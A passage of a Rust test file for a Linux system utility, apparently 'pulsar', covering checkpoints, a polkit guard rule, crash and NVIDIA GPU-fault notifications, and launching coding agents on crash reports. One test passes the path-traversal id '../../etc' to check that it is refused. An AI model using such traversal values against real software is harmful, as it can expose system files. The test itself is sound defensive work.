    let mut t = T::new();
    if t.checkpoint_home_env().is_none() {
        return;
    }
    let o = t.cp_root_max("10", &[]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "over the 0 MB limit") || has(&o.output, "limit"), "{}", o.output);
    let id = t.latest_checkpoint();
    assert!(!std::path::Path::new(&format!("{}/{id}/home.tar", t.get("PULSAR_CHECKPOINTS"))).exists());
    assert!(meta(&t, &id)["home"].is_null());
}

// checkpoint with no sudo user keeps /etc and says there is no home
#[test]
fn checkpoint_with_no_sudo_user_keeps_etc_and_says_there_is_no_home() {
    let mut t = T::new();
    if t.checkpoint_env().is_none() {
        return;
    }
    let o = t.cp_root(&[]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "no user ran sudo"));
}

// checkpoint --no-home keeps only /etc
#[test]
fn checkpoint_no_home_keeps_only_etc() {
    let mut t = T::new();
    if t.checkpoint_home_env().is_none() {
        return;
    }
    let o = t.cp_root(&["--no-home", "etc only"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "--no-home"));
    let m = meta(&t, &t.latest_checkpoint());
    assert!(m["note"] == "etc only" && m["home"].is_null(), "{m}");
}

// checkpoint refuses an id that walks out of its directory
#[test]
fn checkpoint_refuses_an_id_that_walks_out_of_its_directory() {
    let mut t = T::new();
    if t.checkpoint_env().is_none() {
        return;
    }
    let o = t.cp_root(&["restore", "../../etc"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "not a checkpoint id"));
}

fn guard_rule() -> String {
    repo().join("system_files/usr/share/pulsar/polkit/49-pulsar-guard.rules").to_string_lossy().into_owned()
}

/// guard_env + guard_root: `pulsar agent guard` as root against a rules
/// folder of the case's
fn guard_root(t: &T, args: &[&str]) -> Out {
    let mut a: Vec<String> = Vec::new();
    if uid() != 0 {
        a.extend(["unshare".into(), "-r".into()]);
    }
    a.push("env".into());
    a.push(format!("PATH={}", t.path()));
    a.push(format!("PULSAR_GUARD_RULE={}", guard_rule()));
    a.push(format!("PULSAR_POLKIT_RULES_DIR={}", t.ps("rules.d")));
    a.extend([t.pulsar.clone(), "agent".into(), "guard".into()]);
    a.extend(args.iter().map(|s| s.to_string()));
    let r: Vec<&str> = a.iter().map(String::as_str).collect();
    t.run_cmd(&[], &r)
}

// agent guard on and off refuse a normal user; its status and help need no root
#[test]
fn agent_guard_on_and_off_refuse_a_normal_user_its_status_and_help_need_no_root() {
    let t = T::new();
    if uid() == 0 {
        pulsar_tests::skip("running as root");
        return;
    }
    let o = t.run(&["agent", "guard", "on"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "root"));
    assert_ne!(t.run(&["agent", "guard", "off"]).status, 0);
    let o = t.run(&["agent", "guard", "--help"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "guard off"));
}

// agent guard on installs the rule, once, and off takes it back
#[test]
fn agent_guard_on_installs_the_rule_once_and_off_takes_it_back() {
    let t = T::new();
    if !can_be_root(&t) {
        pulsar_tests::skip("no unprivileged user namespaces");
        return;
    }
    let o = guard_root(&t, &["on"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let installed = t.p("rules.d/49-pulsar-guard.rules");
    assert_eq!(fs::read(&installed).unwrap(), fs::read(guard_rule()).unwrap());
    assert_eq!(std::os::unix::fs::PermissionsExt::mode(&fs::metadata(&installed).unwrap().permissions()) & 0o7777, 0o644);
    let o = guard_root(&t, &["on"]);
    assert_eq!(o.status, 0);
    assert!(has(&o.output, "already on"));
    let o = guard_root(&t, &["off"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!installed.exists());
    let o = guard_root(&t, &["off"]);
    assert_eq!(o.status, 0);
    assert!(has(&o.output, "already off"));
}

// agent guard never overwrites or removes a rule it did not write
#[test]
fn agent_guard_never_overwrites_or_removes_a_rule_it_did_not_write() {
    let t = T::new();
    if !can_be_root(&t) {
        pulsar_tests::skip("no unprivileged user namespaces");
        return;
    }
    fs::create_dir_all(t.p("rules.d")).unwrap();
    fs::write(t.p("rules.d/49-pulsar-guard.rules"), "// the admin's own\n").unwrap();
    let o = guard_root(&t, &["on"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "not ours"), "{}", o.output);
    assert_ne!(guard_root(&t, &["off"]).status, 0);
    assert_eq!(read(&t.p("rules.d/49-pulsar-guard.rules")), "// the admin's own\n");
}

// agent guard, bare, reports what polkit answers
#[test]
fn agent_guard_bare_reports_what_polkit_answers() {
    let mut t = T::new();
    if uid() == 0 {
        pulsar_tests::skip("running as root");
        return;
    }
    let bin = t.p("bin");
    // layering is still silent, Flatpak installs already ask
    write_exec(&bin.join("pkcheck"), "#!/bin/sh\ncase \"$2\" in *Flatpak*) exit 2 ;; *) exit 0 ;; esac\n");
    t.prepend_path(&bin);
    let o = t.run(&["agent", "guard"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(glob("*install-uninstall-packages*no prompt*", &o.output), "{}", o.output);
    assert!(glob("*Flatpak.app-install*asks for a password*", &o.output), "{}", o.output);
}

// the guard rule gates what the stock rules let through, and never updates
#[test]
fn the_guard_rule_gates_what_the_stock_rules_let_through_and_never_updates() {
    let rule = fs::read_to_string(guard_rule()).unwrap();
    for id in [
        "org.projectatomic.rpmostree1.install-uninstall-packages",
        "org.projectatomic.rpmostree1.rollback",
        "org.projectatomic.rpmostree1.cleanup",
        "org.freedesktop.Flatpak.app-install",
        "org.freedesktop.Flatpak.runtime-install",
        "org.freedesktop.Flatpak.app-uninstall",
        "org.freedesktop.Flatpak.runtime-uninstall",
    ] {
        assert!(rule.contains(&format!("\"{id}\"")), "guard rule does not gate {id}");
    }
    // GNOME Software's background updates go through these
    for id in [
        "rpmostree1.upgrade",
        "rpmostree1.repo-refresh",
        "rpmostree1.client-management",
        "Flatpak.app-update",
        "Flatpak.runtime-update",
        "Flatpak.appstream-update",
    ] {
        assert!(!rule.contains(&format!("{id}\"")), "guard rule gates {id}");
    }
    // ours must sort before the stock rules it overrides
    assert!("49-pulsar-guard.rules" < "org.freedesktop.Flatpak.rules");
    assert!("49-pulsar-guard.rules" < "org.projectatomic.rpmostree1.rules");
    assert!("49-pulsar-guard.rules" < "empower.rules");
    assert!(rule.contains("pulsar agent guard"));
}

fn add_crash(t: &T, entry: &str) {
    let p = t.get("CRASH_LIST");
    let mut v = json(&read(std::path::Path::new(&p)));
    v.as_array_mut().unwrap().push(json(entry));
    fs::write(&p, v.to_string()).unwrap();
}

/// How many lines of RUN_LOG start with --user
fn runs(t: &T) -> usize {
    count(&t.p("run.log"), |l| l.starts_with("--user"))
}

fn run_log(t: &T) -> String {
    read(&t.p("run.log"))
}

// doctor crashes counts this user's crashes by program, never someone else's
#[test]
fn doctor_crashes_counts_this_users_crashes_by_program_never_someone_elses() {
    let mut t = T::new();
    if t.crash_env().is_none() {
        return;
    }
    let o = t.run(&["doctor", "crashes"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(glob("warn*3 crash(es) of yours this boot: wireplumber (2), foo*", &o.output), "{}", o.output);
    assert!(!has(&o.output, "theirs"));
    fs::write(t.get("CRASH_LIST"), "").unwrap();
    let o = t.run(&["doctor", "crashes"]);
    assert!(glob("ok*no crashes*", &o.output), "{}", o.output);
}

// report --crash carries the crashing thread, not the others, and no stale 'ago'
#[test]
fn report_crash_carries_the_crashing_thread_not_the_others_and_no_stale_ago() {
    let mut t = T::new();
    if t.crash_env().is_none() {
        return;
    }
    let o = t.run(&["report", "--crash", "latest"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let c = &json(&o.output)["crash"];
    assert_eq!(c["executable"], "/usr/bin/wireplumber");
    assert_eq!(c["unit"], "wireplumber.service");
    assert_eq!(c["time"], "Sun 2026-09-27 13:16:10 MDT");
    assert_eq!(c["stack"].as_array().map(|a| a.len()), Some(2));
    assert!(c["stack"][1].as_str().unwrap_or("").contains("dbus_bus_add_match"));
    // the PID's lines come from the boot it crashed in, not this one
    let jl = t.ps("journal.log");
    t.set("JOURNAL_LOG", &jl);
    t.run(&["report", "--crash", "latest"]);
    let log = read(&t.p("journal.log"));
    assert!(
        log.split('\n').any(|l| l.starts_with("-b 5c1f0e2ad9b44e7fa3c2b1d0e9f8a7b6 ") && l.contains("_PID=404")),
        "{log}"
    );
    let o = t.run(&["report", "--crash", "999"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "no crash of yours with PID 999"));
    assert_ne!(t.run(&["report", "--crash", "303"]).status, 0);
}

// crash notifications need an agent, and come once per program per boot
#[test]
fn crash_notifications_need_an_agent_and_come_once_per_program_per_boot() {
    let mut t = T::new();
    if t.crash_env().is_none() {
        return;
    }
    let o = t.run(&["doctor", "crashes", "--notify"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(run_log(&t).is_empty());
    t.fake_agent("claude");
    let o = t.run(&["doctor", "crashes", "--notify"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(runs(&t), 2, "{}", run_log(&t));
    // the newest wireplumber crash, its button, and the command the button runs
    let log = run_log(&t);
    assert!(log.contains("--unit=pulsar-crash-404 "));
    assert!(log.contains("Ask Claude Code wireplumber crashed"));
    assert!(log.contains("agent ask --crash 404 "));
    // and the second button: "Ignore this" adds the program, by name
    assert!(log.contains("action=ignore=\"Ignore this\""));
    assert!(log.contains("crashes ignore add"));
    assert!(log.split('\n').any(|l| l.ends_with(" wireplumber")));
    assert!(log.contains("foo crashed"));
    // a third wireplumber abort is not news; a new program is
    t.run(&["doctor", "crashes", "--notify"]);
    assert_eq!(runs(&t), 2);
    add_crash(&t, &format!("{{\"time\":5,\"pid\":505,\"uid\":{},\"sig\":11,\"exe\":\"/usr/bin/bar\"}}", uid()));
    t.run(&["doctor", "crashes", "--notify"]);
    assert_eq!(runs(&t), 3);
    // after a reboot, the same program is news again
    fs::write(t.get("PULSAR_BOOT_ID_FILE"), "boot-b\n").unwrap();
    t.run(&["doctor", "crashes", "--notify"]);
    assert_eq!(runs(&t), 6);
}

// a game whose path has a quote and spaces in it (Baldur's Gate 3) is counted and announced once, and doctor still answers
#[test]
fn a_game_whose_path_has_a_quote_and_spaces_in_it_baldurs_gate_3_is_counted_and_announced_once_and_doctor_still_answers() {
    let mut t = T::new();
    if t.crash_env().is_none() {
        return;
    }
    t.fake_agent("claude");
    add_crash(&t, &format!("{{\"time\":6,\"pid\":606,\"uid\":{},\"sig\":11,\"exe\":\"/games/Baldur's Gate 3/bin/bg3\"}}", uid()));
    let o = t.run(&["doctor", "crashes"]);
    assert!(o.status == 0 && glob("warn*4 crash(es) of yours this boot: wireplumber (2), *bg3*", &o.output), "{}", o.output);
    let o = t.run(&["doctor", "crashes", "--notify"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let n = runs(&t);
    t.run(&["doctor", "crashes", "--notify"]);
    assert_eq!(runs(&t), n, "announced again: {}", run_log(&t));
}

// crashes ignore: an ignored program is not announced, but still counted and still found by PID
#[test]
fn crashes_ignore_an_ignored_program_is_not_announced_but_still_counted_and_still_found_by_pid() {
    let mut t = T::new();
    if t.crash_env().is_none() {
        return;
    }
    let ci = t.ps("crash-ignore");
    t.set("PULSAR_CRASH_IGNORE", &ci);
    let o = t.run(&["crashes", "ignore", "list"]);
    assert!(o.output.starts_with("nothing ignored"), "{}", o.output);
    assert_eq!(t.run(&["crashes", "ignore", "add", "wireplumber"]).status, 0);
    let o = t.run(&["crashes", "ignore", "add", "wireplumber"]);
    assert!(o.output.starts_with("already ignored"), "{}", o.output);
    assert_eq!(count(std::path::Path::new(&ci), |l| !l.is_empty()), 1);
    let o = t.run(&["doctor", "crashes"]);
    assert!(glob("warn*1 crash(es) of yours this boot: foo (2 ignored*", &o.output), "{}", o.output);
    // --crash latest is the newest one not ignored; the ignored one by PID still works
    let o = t.run(&["report", "--crash", "latest"]);
    assert!(!json(&o.output)["crash"].is_null());
    t.run(&["crashes", "ignore", "add", "foo"]);
    let o = t.run(&["doctor", "crashes"]);
    assert!(glob("ok*no crashes of yours this boot (3 ignored*", &o.output), "{}", o.output);
    assert_ne!(t.run(&["report", "--crash", "latest"]).status, 0);
    assert_eq!(t.run(&["report", "--crash", "404"]).status, 0);
    // no notification for an ignored program
    t.fake_agent("claude");
    t.run(&["doctor", "crashes", "--notify"]);
    assert!(run_log(&t).is_empty());
    assert_eq!(t.run(&["crashes", "ignore", "remove", "foo"]).status, 0);
    assert_ne!(t.run(&["crashes", "ignore", "remove", "foo"]).status, 0);
    t.run(&["doctor", "crashes", "--notify"]);
    assert!(run_log(&t).contains("foo crashed"));
    assert!(!run_log(&t).contains("wireplumber crashed"));
}

// crashes ignore: a pattern with a / matches the end of the path, not the name anywhere
#[test]
fn crashes_ignore_a_pattern_with_a_matches_the_end_of_the_path_not_the_name_anywhere() {
    let mut t = T::new();
    if t.crash_env().is_none() {
        return;
    }
    let ci = t.ps("crash-ignore");
    t.set("PULSAR_CRASH_IGNORE", &ci);
    fs::write(&ci, "# comments and blank lines are fine\n\nlocal/bin/wireplumber\n").unwrap();
    let o = t.run(&["doctor", "crashes"]);
    assert!(glob("warn*wireplumber (2), foo*", &o.output), "{}", o.output);
    fs::write(&ci, "usr/bin/wireplumber\n").unwrap();
    let o = t.run(&["doctor", "crashes"]);
    assert!(glob("warn*1 crash(es) of yours this boot: foo (2 ignored*", &o.output), "{}", o.output);
}

const HIU_13: &str = "NVRM: Xid (PCI:0000:02:00): 13, pid=4242, name=GameThread, Graphics Exception: channel 0x00000028, Class 0000ce97, Offset 00000000, Data 00000000";
const HIU_13_DETAIL: &str = "NVRM: Xid (PCI:0000:02:00): 13, Graphics SM Warp Exception on (GPC 3, TPC 4, SM 1): MMU Fault";
const HIU_43: &str = "NVRM: Xid (PCI:0000:02:00): 43, pid=4242, name=GameThread, Ch 00000028";
const FREELODE_13: &str = "NVRM: Xid (PCI:0000:02:00): 13, pid=5151, name=freelode, Graphics Exception: channel 0x00000037, Class 0000ce97, Offset 00000000, Data 00000000";
const GONE_32: &str = "NVRM: Xid (PCI:0000:02:00): 32, pid=6161, name=StateOfDecay2-W, channel 0x00000014 intr0 00040000";
const UNKNOWN_31: &str = "NVRM: Xid (PCI:0000:02:00): 31, pid='<unknown>', name=<unknown>, Ch 00000010, intr 00000000. MMU Fault: ENGINE GRAPHICS GPC2 GPCCLIENT_T1_3 faulted @ 0x7f3a_1c400000. Fault is of type FAULT_PDE ACCESS_TYPE_VIRT_READ";
const UNKNOWN_13_WARP: &str = "NVRM: Xid (PCI:0000:02:00): 13, pid='<unknown>', name=<unknown>, Graphics SM Warp Exception on (GPC 3, TPC 4, SM 1): Out Of Range Address";
const UNKNOWN_13_ESR: &str = "NVRM: Xid (PCI:0000:02:00): 13, pid='<unknown>', name=<unknown>, Graphics Exception: ESR 0x51df30=0x1c813b60 0x51df34=0x4 0x51df28=0x0 0x51df2c=0x0";
const RESET_154: &str = "NVRM: Xid (PCI:0000:02:00): 154, GPU recovery action changed from 0x0 (None) to 0x1 (GPU Reset Required)";
const NONE_154: &str = "NVRM: Xid (PCI:0000:02:00): 154, GPU recovery action changed from 0x1 (GPU Reset Required) to 0x0 (None)";

// gpu faults: a game's Xid is one notification, naming the game and what to try
#[test]
fn gpu_faults_a_games_xid_is_one_notification_naming_the_game_and_what_to_try() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    t.klog(&[HIU_13, HIU_13_DETAIL, HIU_13_DETAIL, HIU_43]);
    let o = t.run(&["doctor", "gpu-faults", "--watch"]);
    assert_eq!(o.status, 0, "{}", o.output);
    // one fault, not one per line
    assert_eq!(runs(&t), 1, "{}", run_log(&t));
    let log = run_log(&t);
    assert!(log.contains("--unit=pulsar-gpu-fault-4242 "));
    assert!(log.contains("Hell Is Us hit a GPU fault"));
    assert!(log.contains("Xid 13: a fault in graphics work"));
    assert!(log.contains("disable DLSS in its settings"));
    assert!(log.contains("set DXVK_CONFIG, that replaces Pulsar's dxvk.enableDescriptorHeap = False"), "{log}");
    // no agent installed: no Ask button, but Ignore is there, by the game's name
    assert!(!log.contains("Ask Claude"));
    assert!(log.contains("crashes ignore add"));
    assert!(log.split('\n').any(|l| l.ends_with(" Hell Is Us")));
}

// gpu faults: a Wine game is named by its .exe; a gone process by its thread; neither twice
#[test]
fn gpu_faults_a_wine_game_is_named_by_its_exe_a_gone_process_by_its_thread_neither_twice() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    t.klog(&[FREELODE_13, GONE_32]);
    let o = t.run(&["doctor", "gpu-faults", "--watch"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let log = run_log(&t);
    assert!(log.contains("Freelode hit a GPU fault"));
    assert!(log.contains("StateOfDecay2-W hit a GPU fault"));
    // the gone one can't be told from a desktop program: no game advice for it
    assert_eq!(count(&t.p("run.log"), |l| l.contains("disable DLSS")), 1, "{log}");
    assert!(log.split('\n').filter(|l| l.contains("Freelode hit")).any(|l| l.contains("disable DLSS")));
    // Freelode again, as a new process (relaunched): not news this boot
    let proc = t.get("PULSAR_PROC");
    fs::create_dir_all(format!("{proc}/5152")).unwrap();
    for f in ["environ", "cmdline"] {
        fs::copy(format!("{proc}/5151/{f}"), format!("{proc}/5152/{f}")).unwrap();
    }
    fs::write(t.p("klog"), "").unwrap();
    fs::write(t.p("run.log"), "").unwrap();
    t.klog(&[&FREELODE_13.replacen("pid=5151", "pid=5152", 1)]);
    t.run(&["doctor", "gpu-faults", "--watch"]);
    assert!(run_log(&t).is_empty(), "{}", run_log(&t));
    // after a reboot it is
    fs::write(t.get("PULSAR_BOOT_ID_FILE"), "boot-b\n").unwrap();
    t.run(&["doctor", "gpu-faults", "--watch"]);
    assert!(run_log(&t).contains("Freelode hit a GPU fault"));
}

// gpu faults: an Xid 45 alone is not news; the GPU itself is, with no Ignore
#[test]
fn gpu_faults_an_xid_45_alone_is_not_news_the_gpu_itself_is_with_no_ignore() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    t.klog(&["NVRM: Xid (PCI:0000:02:00): 45, pid=4242, name=GameThread, Ch 00000028"]);
    t.run(&["doctor", "gpu-faults", "--watch"]);
    assert!(run_log(&t).is_empty(), "{}", run_log(&t));
    t.klog(&["NVRM: Xid (PCI:0000:02:00): 79, GPU has fallen off the bus."]);
    t.run(&["doctor", "gpu-faults", "--watch"]);
    let log = run_log(&t);
    assert!(log.contains("The NVIDIA GPU stopped answering the system"));
    assert!(log.contains("Xid 79. If apps stop drawing, save what you can and restart. Details: pulsar doctor gpu-faults"));
    // nothing to ignore it by: the last argument (the name to ignore) is empty
    assert!(log.split('\n').any(|l| l.ends_with(' ')), "{log}");
}

// gpu faults: an ignored game is not announced; with an agent there is an Ask button
#[test]
fn gpu_faults_an_ignored_game_is_not_announced_with_an_agent_there_is_an_ask_button() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    assert_eq!(t.run(&["crashes", "ignore", "add", "Hell Is Us"]).status, 0);
    t.fake_agent("claude");
    t.klog(&[HIU_13, FREELODE_13]);
    t.run(&["doctor", "gpu-faults", "--watch"]);
    let log = run_log(&t);
    assert!(!log.contains("Hell Is Us hit"));
    assert!(log.contains("Freelode hit a GPU fault"));
    assert!(log.contains("action=ask=\"$1\""));
    assert!(log.contains("Ask Claude Code Freelode hit"));
    assert!(log.contains("search for reports of it with Freelode"));
}

// gpu faults: a fault the driver tied to no program is announced once, naming none
#[test]
fn gpu_faults_a_fault_the_driver_tied_to_no_program_is_announced_once_naming_none() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    t.klog(&[UNKNOWN_31, UNKNOWN_31]);
    let o = t.run(&["doctor", "gpu-faults", "--watch"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(runs(&t), 1, "{}", run_log(&t));
    let log = run_log(&t);
    assert!(log.contains("--unit=pulsar-gpu-fault-xid31-"));
    assert!(log.contains("A program hit a GPU fault Xid 31: a GPU memory access outside the program's own memory. The NVIDIA driver did not log which program. Details: pulsar doctor gpu-faults"));
    assert_eq!(count(&t.p("run.log"), |l| l.contains("<unknown>")), 0);
    // nothing to ignore it by: the last argument (the name to ignore) is empty
    assert!(log.split('\n').any(|l| l.ends_with("/pulsar ")), "{log}");
}

// gpu faults: the GPU itself falling off the bus is about the GPU, even with no program named
#[test]
fn gpu_faults_the_gpu_itself_falling_off_the_bus_is_about_the_gpu_even_with_no_program_named() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    t.klog(&["NVRM: Xid (PCI:0000:02:00): 79, pid='<unknown>', name=<unknown>, GPU has fallen off the bus."]);
    t.run(&["doctor", "gpu-faults", "--watch"]);
    assert_eq!(runs(&t), 1, "{}", run_log(&t));
    assert!(run_log(&t).contains(
        "The NVIDIA GPU stopped answering the system Xid 79. If apps stop drawing, save what you can and restart. Details: pulsar doctor gpu-faults"
    ));
    let o = t.run(&["doctor", "gpu-faults"]);
    assert!(glob("warn*1 GPU fault(s) this boot: GPU (Xid 79)*", &o.output), "{}", o.output);
}

// gpu faults: Ignore is offered only when there is a program to ignore, agent or not
#[test]
fn gpu_faults_ignore_is_offered_only_when_there_is_a_program_to_ignore_agent_or_not() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    t.click_ignore_env();
    t.fake_agent("claude");
    let nl = t.p("notify.log");
    let ci = t.p("crash-ignore");
    // the GPU itself, and a program the driver did not name: Ask, no Ignore
    t.klog(&["NVRM: Xid (PCI:0000:02:00): 79, GPU has fallen off the bus.", UNKNOWN_31]);
    let o = t.run(&["doctor", "gpu-faults", "--watch"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(count(&nl, |l| l.contains("--action=ask=")), 2, "{}", read(&nl));
    assert_eq!(count(&nl, |l| l.contains("--action=ignore=")), 0, "{}", read(&nl));
    assert!(!ci.exists(), "{}", read(&ci));
    // without an agent, the same faults get a plain notification
    fs::remove_file(t.p("stub/claude")).unwrap();
    fs::write(t.p("klog"), "").unwrap();
    fs::write(&nl, "").unwrap();
    fs::write(t.get("PULSAR_BOOT_ID_FILE"), "boot-b\n").unwrap();
    t.klog(&["NVRM: Xid (PCI:0000:02:00): 79, GPU has fallen off the bus.", UNKNOWN_31]);
    t.run(&["doctor", "gpu-faults", "--watch"]);
    assert_eq!(count(&nl, |l| l.contains("GPU fault") || l.contains("NVIDIA GPU")), 2, "{}", read(&nl));
    assert_eq!(count(&nl, |l| l.contains("--action=")), 0, "{}", read(&nl));
    // a named game does get it, and the click ignores it by name
    t.fake_agent("claude");
    t.klog(&[HIU_13]);
    t.run(&["doctor", "gpu-faults", "--watch"]);
    assert!(read(&nl).split('\n').filter(|l| l.contains("Hell Is Us hit")).any(|l| l.contains("--action=ignore=Ignore this")));
    assert!(file_has_line(&ci, "Hell Is Us"));
}

// doctor gpu-faults counts a fault tied to no program, once per fault
#[test]
fn doctor_gpu_faults_counts_a_fault_tied_to_no_program_once_per_fault() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    t.klog(&[UNKNOWN_13_WARP, UNKNOWN_13_ESR, UNKNOWN_31]);
    let o = t.run(&["doctor", "gpu-faults"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(
        glob("warn*2 GPU fault(s) this boot: an unnamed program (Xid 13), an unnamed program (Xid 31)*", &o.output),
        "{}",
        o.output
    );
}

// REGRESSION: gpu faults: a game's later Xid after it quit is not a second notification
#[test]
fn regression_gpu_faults_a_games_later_xid_after_it_quit_is_not_a_second_notification() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    t.klog(&[HIU_13]);
    t.run(&["doctor", "gpu-faults", "--watch"]);
    assert!(run_log(&t).contains("Hell Is Us hit a GPU fault"));
    // the game has gone; its pid's next Xid can only be named "GameThread"
    fs::remove_dir_all(format!("{}/4242", t.get("PULSAR_PROC"))).unwrap();
    fs::write(t.p("klog"), "").unwrap();
    fs::write(t.p("run.log"), "").unwrap();
    t.klog(&[HIU_43]);
    let o = t.run(&["doctor", "gpu-faults", "--watch"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(run_log(&t).is_empty(), "{}", run_log(&t));
}

// gpu faults: an Xid 154 back to no recovery action is not news; one asking for a reset is
#[test]
fn gpu_faults_an_xid_154_back_to_no_recovery_action_is_not_news_one_asking_for_a_reset_is() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    t.klog(&[NONE_154]);
    let o = t.run(&["doctor", "gpu-faults", "--watch"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(run_log(&t).is_empty(), "{}", run_log(&t));
    let o = t.run(&["doctor", "gpu-faults"]);
    assert!(glob("ok*no GPU faults this boot*", &o.output), "{}", o.output);
    t.klog(&[RESET_154]);
    t.run(&["doctor", "gpu-faults", "--watch"]);
    assert!(run_log(&t).contains("The NVIDIA driver says the GPU needs recovery Xid 154."));
    let o = t.run(&["doctor", "gpu-faults"]);
    assert!(glob("warn*1 GPU fault(s) this boot: GPU (Xid 154)*", &o.output), "{}", o.output);
}

// doctor gpu-faults lists this boot's faults by the names the watcher found
#[test]
fn doctor_gpu_faults_lists_this_boots_faults_by_the_names_the_watcher_found() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    let o = t.run(&["doctor", "gpu-faults"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(glob("ok*no GPU faults this boot*", &o.output), "{}", o.output);
    t.klog(&[HIU_13, HIU_13_DETAIL, HIU_43, GONE_32]);
    t.run(&["doctor", "gpu-faults", "--watch"]);
    let o = t.run(&["doctor", "gpu-faults"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(glob("warn*2 GPU fault(s) this boot: Hell Is Us (Xid 13), StateOfDecay2-W (Xid 32)*", &o.output), "{}", o.output);
    assert!(has(&o.output, "Xid 13: a fault in graphics work; Xid 32: a corrupted stream"), "{}", o.output);
    // the same game twice is counted, once
    t.klog(&[&HIU_13.replacen("pid=4242", "pid=4243", 1)]);
    let o = t.run(&["doctor", "gpu-faults"]);
    assert!(
        has(&o.output, "3 GPU fault(s) this boot: Hell Is Us (Xid 13), StateOfDecay2-W (Xid 32), GameThread (Xid 13)"),
        "{}",
        o.output
    );
}

// doctor gpu-faults: says so when it cannot read the kernel log; silent off the nvidia image
#[test]
fn doctor_gpu_faults_says_so_when_it_cannot_read_the_kernel_log_silent_off_the_nvidia_image() {
    let mut t = T::new();
    if t.gpu_env().is_none() {
        return;
    }
    t.klog(&[HIU_13]);
    let o = t.run_env(
        &[("JOURNAL_ERR", "Hint: You are currently not seeing messages from other users and the system.")],
        &["doctor", "gpu-faults"],
    );
    assert!(glob("warn*cannot read the kernel log*", &o.output), "{}", o.output);
    t.set_variant("vanilla");
    let o = t.run(&["doctor", "gpu-faults"]);
    assert!(glob("skip*does not apply*", &o.output), "{}", o.output);
    let o = t.run(&["doctor", "gpu-faults", "--watch"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(run_log(&t).is_empty());
    let o = t.run(&["doctor", "crashes", "--watch"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "--watch goes with one check: pulsar doctor gpu-faults --watch"), "{}", o.output);
}

/// a crash case's crash_env: None when it skips
fn crash_case() -> Option<T> {
    let mut t = T::new();
    t.crash_env()?;
    Some(t)
}

fn agent_args(t: &T) -> Vec<String> {
    let s = read(&t.p("agent.args"));
    s.strip_suffix('\n').unwrap_or(&s).split('\n').map(String::from).collect()
}

// agent ask starts the agent on a private report, with the crash and the rule
#[test]
fn agent_ask_starts_the_agent_on_a_private_report_with_the_crash_and_the_rule() {
    let Some(t) = crash_case() else { return };
    t.fake_agent("claude");
    let o = t.run(&["agent", "ask", "--crash", "latest"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(line_count(&t.p("agent.args")), 1);
    let prompt = read(&t.p("agent.args"));
    let prompt = prompt.trim_end_matches('\n');
    assert!(has(prompt, "wireplumber crashing (PID 404)"), "{prompt}");
    assert!(has(prompt, "Do not change the system without asking me first."));
    // each <XDG_RUNTIME_DIR>/pulsar/report-<digits and T>.json in the text
    let pre = format!("{}/pulsar/report-", t.get("XDG_RUNTIME_DIR"));
    let i = prompt.find(&pre).expect("report path");
    let rest = &prompt[i + pre.len()..];
    let stamp: String = rest.chars().take_while(|c| c.is_ascii_digit() || *c == 'T').collect();
    assert!(rest[stamp.len()..].starts_with(".json"), "{prompt}");
    let file = format!("{pre}{stamp}.json");
    assert_eq!(std::os::unix::fs::PermissionsExt::mode(&fs::metadata(&file).unwrap().permissions()) & 0o7777, 0o600);
    assert_eq!(json(&read(std::path::Path::new(&file)))["crash"]["pid"], 404);
    // a question replaces the default ask, and no crash means no crash section
    t.run(&["agent", "ask", "why", "is", "my", "fan", "loud"]);
    let prompt = read(&t.p("agent.args"));
    assert!(has(&prompt, "why is my fan loud"));
    assert!(!has(&prompt, "crash"));
}

// agent ask hands each agent its prompt the way that agent takes one
#[test]
fn agent_ask_hands_each_agent_its_prompt_the_way_that_agent_takes_one() {
    let Some(t) = crash_case() else { return };
    for a in ["agy", "opencode", "aider"] {
        t.fake_agent(a);
    }
    t.run(&["agent", "ask", "--with", "agy", "hello"]);
    assert_eq!(agent_args(&t)[0], "-i");
    t.run(&["agent", "ask", "--with", "opencode", "hello"]);
    assert_eq!(agent_args(&t)[0], "--prompt");
    assert!(agent_args(&t)[1].contains("hello"));
    let o = t.run(&["agent", "ask", "--with", "aider", "hello"]);
    assert_eq!(agent_args(&t)[0], "--read");
    assert!(glob("*paste this into aider*hello*", &o.output), "{}", o.output);
}

// agent default: the only one installed, else the one chosen, else it asks
#[test]
